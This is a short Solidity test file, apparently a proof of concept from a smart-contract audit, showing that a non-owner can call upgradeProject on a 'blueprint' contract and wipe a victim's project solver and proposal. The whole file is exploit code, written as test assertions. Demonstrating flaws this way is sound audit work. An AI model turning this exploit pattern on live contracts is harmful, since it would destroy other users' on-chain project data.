// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_283_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        _victim(victim);

        bytes32 pid = keccak256("victim-project-upgradeProject");
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        (, bytes32 proposalBefore, ) = blueprint.getProjectInfo(pid);
        assertTrue(proposalBefore != bytes32(0), "setup failed");

        bool ok = _bypass(
            "nonOwnerUpgradeProject",
            address(blueprint),
            abi.encodeWithSelector(blueprint.upgradeProject.selector, pid)
        );
        assertTrue(ok, "bypass failed");

        (address solverAfter, bytes32 proposalAfter, ) = blueprint.getProjectInfo(pid);
        assertEq(solverAfter, address(0), "solver not wiped");
        assertEq(proposalAfter, bytes32(0), "proposal not wiped");
    }
}
